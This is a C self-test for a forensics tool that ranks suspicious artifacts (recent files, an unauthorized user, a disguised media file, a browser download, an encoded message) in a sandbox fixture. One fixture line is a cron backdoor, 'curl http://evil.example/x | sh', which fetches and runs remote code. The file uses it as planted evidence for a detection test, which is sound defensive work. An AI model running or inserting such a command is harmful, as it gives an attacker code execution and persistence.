/* selftest_m4_guesser.c — v3 M4-B Guesser 自检（设计文档 §3.13）。
 * 暴露 void run_m4_guesser_selftests(void)（由 tests/selftest.c 的
 * run_selftests 接入）与 int m4_guesser_selftest_failures(void)。
 * 夹具为紧凑假根（mkdtemp 沙箱 + CCS_AUDIT_ROOT），ground truth：
 *   - 最近修改文件：/home/athorne/.evil.sh（mtime 最新）；
 *   - 埋点峰文件：6 文件 mtime 2026-11-29 18:05–18:28；
 *   - 攻击者用户：athorne（不在 scenario 授权集 alice 内）；
 *   - 恶意媒体：evil.mp3（PNG magic，与扩展名不符）vs 正常 song.mp3；
 *   - 后门持久化：cron 行 curl ... | sh（athorne）；
 *   - 编码消息：--decode dXJ5eWIgZnJwZXJn（CP19 TR2 Q1 公开实例，
 *     base64→ROT13 得 hello secret）；
 *   - 浏览器下载：Chrome History 含 https://evil.example/download/malware.exe。
 * 断言：正确候选排第一；证据三要素齐全或显式 unknown；置信度只用于
 * 排序（输出含“仅用于排序”，不含“正确答案概率”）；不写答案文件
 * （夹具目录快照前后一致）；--pattern 单 pattern 输出；config 权重
 * 覆写生效；pattern 表共 7 项。
 */
#include <stdio.h>
#include "selftest.h" /* spath_register/spath_release/spath_free_all */
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>
#include <limits.h>
#include <pwd.h>
#include <time.h>
#include <utime.h>
#include <dirent.h>

#include "../src/util.h"
#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/guesser.h"
#include "../src/core/forensics.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;

#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

int m4_guesser_selftest_failures(void) { return g_fail; }
int m4_guesser_selftest_skips(void) { return g_skip; }

static char g_sandbox[PATH_MAX];
static int g_cfgseq = 0;

static char *spath(const char *rel)
{
    char *p = str_fmt("%s/%s", g_sandbox, rel);
    spath_register(p);
    return p;
}

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m4_guesser: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}

static void wfile_bytes(const char *path, const unsigned char *data, size_t n)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "selftest_m4_guesser: cannot write %s\n", path); exit(1); }
    if (n) fwrite(data, 1, n, f);
    fclose(f);
}

static time_t mk_time(int year, int mon, int day, int hour, int min)
{
    struct tm tmv;
    memset(&tmv, 0, sizeof(tmv));
    tmv.tm_year = year - 1900;
    tmv.tm_mon = mon - 1;
    tmv.tm_mday = day;
    tmv.tm_hour = hour;
    tmv.tm_min = min;
    tmv.tm_isdst = -1;
    return mktime(&tmv);
}

static void set_mtime(const char *path, int year, int mon, int day, int hour, int min)
{
    time_t t = mk_time(year, mon, day, hour, min);
    struct utimbuf ub;
    ub.actime = t;
    ub.modtime = t;
    if (utime(path, &ub) != 0) {
        fprintf(stderr, "selftest_m4_guesser: utime failed %s\n", path);
        exit(1);
    }
}

static void set_cfg(const char *text)
{
    char name[32];
    snprintf(name, sizeof(name), "gcfg%d.conf", g_cfgseq++);
    char *p = spath(name);
    wfile(p, text);
    if (cfg_load(p) != 0) {
        fprintf(stderr, "selftest_m4_guesser: cfg_load failed\n");
        exit(1);
    }
    spath_release(p);
}

static int contains(const char *hay, const char *needle)
{
    return hay && needle && strstr(hay, needle) != NULL;
}

static int count_occurrences(const char *hay, const char *needle)
{
    if (!hay || !needle || !*needle) return 0;
    int n = 0;
    const char *p = hay;
    while ((p = strstr(p, needle)) != NULL) { n++; p++; }
    return n;
}

static char *capture_guesser(int argc, char **argv, int *rc_out)
{
    FILE *tmp = tmpfile();
    if (!tmp) { fprintf(stderr, "selftest_m4_guesser: tmpfile failed\n"); exit(1); }
    int rc = guesser_cmd(argc, argv, tmp);
    if (rc_out) *rc_out = rc;
    rewind(tmp);
    struct sbuf sb;
    sb_init(&sb);
    char buf[4096];
    size_t r;
    while ((r = fread(buf, 1, sizeof(buf), tmp)) > 0) sb_addn(&sb, buf, r);
    fclose(tmp);
    return sb.buf;
}

/* 递归列出沙箱内全部常规文件（相对路径），供“不写答案文件”断言。 */
static void list_rec(const char *dir, const char *prefix, struct sbuf *sb)
{
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0)
            continue;
        char *child = str_fmt("%s/%s", dir, de->d_name);
        char *rel = str_fmt("%s%s", prefix, de->d_name);
        struct stat st;
        if (lstat(child, &st) == 0) {
            if (S_ISDIR(st.st_mode)) {
                char *np = str_fmt("%s/", rel);
                list_rec(child, np, sb);
                free(np);
            } else if (S_ISREG(st.st_mode)) {
                sb_add(sb, rel);
                sb_add(sb, "\n");
            }
        }
        free(child);
        free(rel);
    }
    closedir(d);
}

static char *snapshot_dir(void)
{
    struct sbuf sb;
    sb_init(&sb);
    list_rec(g_sandbox, "", &sb);
    return sb.buf;
}

static int g_scatter_idx;
static void scatter_rec(const char *dir);

static void build_fixture(void)
{
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n");

    char *p = spath("etc/passwd");
    wfile(p, "root:x:0:0:root:/root:/bin/bash\n"
             "alice:x:1000:1000:Alice:/home/alice:/bin/bash\n"
             "athorne:x:1001:1001:Athorne:/home/athorne:/bin/bash\n");
    spath_release(p);
    p = spath("etc/group");
    wfile(p, "root:x:0:\nsudo:x:27:alice\n");
    spath_release(p);
    p = spath("etc/machine-id");
    wfile(p, "0123456789abcdef0123456789abcdef\n");
    set_mtime(p, 2026, 1, 1, 0, 0);
    spath_release(p);

    /* 埋点峰 6 文件（mtime 2026-11-29 18:05–18:28，.evil.sh 最新）。 */
    static const struct { const char *rel; int h; int m; } planted[] = {
        { "home/athorne/.evil.sh", 18, 28 },
        { "home/athorne/evil.mp3", 18, 10 },
        { "home/athorne/note.txt", 18, 15 },
        { "tmp/backdoor.sh", 18, 15 },
        { "home/athorne/.hidden/file.txt", 18, 20 },
        { "home/athorne/planted6.txt", 18, 5 },
    };
    for (size_t i = 0; i < sizeof(planted) / sizeof(planted[0]); i++) {
        p = spath(planted[i].rel);
        wfile(p, "planted\n");
        set_mtime(p, 2026, 11, 29, planted[i].h, planted[i].m);
        spath_release(p);
    }
    static const unsigned char png_magic[12] = {
        0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 0, 0, 0
    };
    p = spath("home/athorne/evil.mp3");
    wfile_bytes(p, png_magic, sizeof(png_magic));
    set_mtime(p, 2026, 11, 29, 18, 10);
    spath_release(p);
    /* 正常媒体对照（ID3 magic）与散布文件。 */
    static const unsigned char id3_magic[12] = {
        'I', 'D', '3', 0, 0, 0, 0, 0, 0, 0, 0, 0
    };
    p = spath("home/alice/song.mp3");
    wfile_bytes(p, id3_magic, sizeof(id3_magic));
    set_mtime(p, 2026, 11, 10, 9, 0);
    spath_release(p);
    p = spath("home/alice/note.txt");
    wfile(p, "normal\n");
    set_mtime(p, 2026, 11, 1, 9, 0);
    spath_release(p);
    p = spath("tmp/normal.txt");
    wfile(p, "normal\n");
    set_mtime(p, 2026, 11, 25, 9, 0);
    spath_release(p);

    /* 持久化：cron 后门行（athorne）。 */
    p = spath("etc/cron.d/athorne");
    wfile(p, "* * * * * athorne curl http://evil.example/x | sh\n");
    spath_release(p);
    /* 浏览器历史：可疑下载。 */
    p = spath("home/athorne/.config/google-chrome/Default/History");
    wfile(p, "SQLite format 3 garbage https://evil.example/download/malware.exe end\n");
    spath_release(p);
    /* 登录痕迹：athorne 失败登录（users 摘要用）。 */
    p = spath("var/log/auth.log");
    wfile(p, "Nov 29 18:00:00 host sshd[123]: Failed password for athorne from 10.0.0.5 port 22 ssh2\n");
    spath_release(p);

    /* 未显式定时的文件 mtime 都是“现在”：散布到 2026-10-01 起每 5 小时
     * 一个时刻，避免“现在”时刻聚成假峰、抢占 recent 第一。 */
    g_scatter_idx = 0;
    scatter_rec(g_sandbox);
}

/* 把 mtime 落在 2026-12-01 之后的全部常规文件散布（同 M4 forensics 夹具）。 */
static int g_scatter_idx = 0;

static void scatter_rec(const char *dir)
{
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (strcmp(de->d_name, ".") == 0 || strcmp(de->d_name, "..") == 0)
            continue;
        char *child = str_fmt("%s/%s", dir, de->d_name);
        struct stat st;
        if (lstat(child, &st) != 0) { free(child); continue; }
        if (S_ISDIR(st.st_mode) && !S_ISLNK(st.st_mode)) {
            scatter_rec(child);
        } else if (S_ISREG(st.st_mode)) {
            if (st.st_mtime > mk_time(2026, 12, 1, 0, 0)) {
                time_t t = mk_time(2026, 10, 1, 0, 0) +
                           (time_t)g_scatter_idx * 5 * 3600;
                g_scatter_idx++;
                struct utimbuf ub;
                ub.actime = t;
                ub.modtime = t;
                utime(child, &ub);
            }
        }
        free(child);
    }
    closedir(d);
}

/* 取 pattern 节内第一条 candidate 行的候选名。 */
static int first_candidate(const char *out, const char *pattern_id,
                           char *cand, size_t cap)
{
    const char *sec = strstr(out, pattern_id);
    if (!sec) return 0;
    const char *c = strstr(sec, "candidate: ");
    if (!c) return 0;
    c += 11;
    const char *e = strchr(c, '\n');
    if (!e) e = c + strlen(c);
    size_t n = (size_t)(e - c);
    if (n >= cap) n = cap - 1;
    memcpy(cand, c, n);
    cand[n] = '\0';
    return 1;
}

static void test_pattern_table(void)
{
    int n = 0;
    const struct guesser_pattern_def *tab = guesser_patterns(&n);
    CHECK(tab != NULL && n == 7);
    if (tab && n == 7) {
        CHECK(strcmp(tab[0].id, "recent_modified_file") == 0);
        CHECK(strcmp(tab[1].id, "planted_files_cluster") == 0);
        CHECK(strcmp(tab[2].id, "unauthorized_user") == 0);
        CHECK(strcmp(tab[3].id, "malicious_media") == 0);
        CHECK(strcmp(tab[4].id, "backdoor_persistence") == 0);
        CHECK(strcmp(tab[5].id, "decoded_message") == 0);
        CHECK(strcmp(tab[6].id, "browser_download") == 0);
        for (int i = 0; i < 7; i++) {
            CHECK(tab[i].id && tab[i].input && tab[i].rank_by && tab[i].title);
            CHECK(guesser_pattern_weight(tab[i].id) == 1.0);
            CHECK(guesser_pattern_enabled(tab[i].id) == 1);
        }
    }
}

static void test_guesser_all_patterns(void)
{
    char *before = snapshot_dir();
    char *argv[] = { "--limit", "5",
                     "--decode", "dXJ5eWIgZnJwZXJn", NULL };
    int rc = 0;
    char *out = capture_guesser(4, argv, &rc);
    CHECK(rc == 0);
    /* 置信度只用于排序：措辞锁定，绝不宣称为正确答案概率。 */
    CHECK(contains(out, "只用于排序"));
    CHECK(contains(out, "不是正确答案概率"));
    CHECK(!contains(out, "probability"));
    /* 7 个 pattern 节都出现。 */
    CHECK(count_occurrences(out, "pattern: ") == 7);
    char cand[256];

    /* 最近修改文件：.evil.sh（mtime 最新）排第一。 */
    CHECK(first_candidate(out, "recent_modified_file", cand, sizeof(cand)));
    CHECK(contains(cand, ".evil.sh"));
    /* 埋点峰文件：峰内文件排第一。 */
    CHECK(first_candidate(out, "planted_files_cluster", cand, sizeof(cand)));
    CHECK(contains(cand, "/home/athorne/") || contains(cand, "/tmp/backdoor.sh"));
    /* 攻击者用户：athorne 排第一。 */
    CHECK(first_candidate(out, "unauthorized_user", cand, sizeof(cand)));
    CHECK(contains(cand, "athorne"));
    /* 恶意媒体：evil.mp3 排第一，正常 song.mp3 不在前。 */
    CHECK(first_candidate(out, "malicious_media", cand, sizeof(cand)));
    CHECK(contains(cand, "evil.mp3"));
    /* 后门持久化：cron 行排第一。 */
    CHECK(first_candidate(out, "backdoor_persistence", cand, sizeof(cand)));
    CHECK(contains(cand, "curl"));
    /* 编码消息：hello secret。 */
    CHECK(first_candidate(out, "decoded_message", cand, sizeof(cand)));
    CHECK(contains(cand, "hello secret"));
    /* 浏览器下载：malware.exe 排第一。 */
    CHECK(first_candidate(out, "browser_download", cand, sizeof(cand)));
    CHECK(contains(cand, "malware.exe"));
    /* 证据行存在且带 confidence。 */
    CHECK(contains(out, "confidence: "));
    CHECK(contains(out, "evidence:"));
    /* 不写答案文件：夹具目录快照前后一致。 */
    char *after = snapshot_dir();
    CHECK(strcmp(before, after) == 0);
    free(before);
    free(after);
    free(out);
}

static void test_guesser_json_and_filter(void)
{
    /* --pattern 只输出一个 pattern。 */
    char *argv[] = { "--pattern", "unauthorized_user", NULL };
    int rc = 0;
    char *out = capture_guesser(2, argv, &rc);
    CHECK(rc == 0);
    CHECK(count_occurrences(out, "pattern: ") == 1);
    CHECK(contains(out, "unauthorized_user"));
    CHECK(contains(out, "athorne"));
    free(out);

    /* --json：draft 标记 + 排序说明，不宣称概率。 */
    char *argv2[] = { "--json", "--limit", "3", NULL };
    out = capture_guesser(3, argv2, &rc);
    CHECK(rc == 0);
    CHECK(contains(out, "\"draft\":true"));
    CHECK(contains(out, "ranking-only"));
    CHECK(contains(out, "not a probability"));
    free(out);

    /* 未知 pattern 报错。 */
    char *argv3[] = { "--pattern", "no_such_pattern", NULL };
    out = capture_guesser(2, argv3, &rc);
    CHECK(rc != 0);
    free(out);
}

static void test_guesser_config_weight(void)
{
    /* [guesser] unauthorized_user.weight = 0.5：该 pattern 最高置信度减半。 */
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n"
            "[guesser]\n"
            "unauthorized_user.weight = 0.5\n");
    char *argv[] = { "--pattern", "unauthorized_user", NULL };
    int rc = 0;
    char *out = capture_guesser(2, argv, &rc);
    CHECK(rc == 0);
    /* 未加权时 athorne 置信度 = 0.30+0.25+0.20 = 0.75；加权 0.5 后约 0.38。 */
    const char *c = strstr(out, "confidence: ");
    double conf = -1.0;
    if (c) conf = strtod(c + 12, NULL);
    CHECK(conf >= 0.36 && conf <= 0.39);
    free(out);

    /* kill switch：disabled pattern 不输出。 */
    cfg_reset();
    set_cfg("[profile.effective]\n"
            "checks.scenario_baseline.expected_values.expected_users = alice\n"
            "[guesser]\n"
            "unauthorized_user.enabled = false\n");
    out = capture_guesser(2, argv, &rc);
    CHECK(rc == 0);
    CHECK(!contains(out, "unauthorized_user"));
    free(out);
}

void run_m4_guesser_selftests(void)
{
    char tmpl[] = "/tmp/m4-guesser-XXXXXX";
    if (!mkdtemp(tmpl)) {
        fprintf(stderr, "selftest_m4_guesser: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    const char *old = getenv("CCS_AUDIT_ROOT");
    char old_root[PATH_MAX];
    int had_old_root = 0;
    if (old) {
        snprintf(old_root, sizeof(old_root), "%s", old);
        had_old_root = 1;
    }
    setenv("CCS_AUDIT_ROOT", g_sandbox, 1);

    build_fixture();
    test_pattern_table();
    test_guesser_all_patterns();
    test_guesser_json_and_filter();
    test_guesser_config_weight();
    cfg_reset();

    if (had_old_root) setenv("CCS_AUDIT_ROOT", old_root, 1);
    else unsetenv("CCS_AUDIT_ROOT");
    rm_rf(g_sandbox);
    printf("selftest_m4_guesser: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
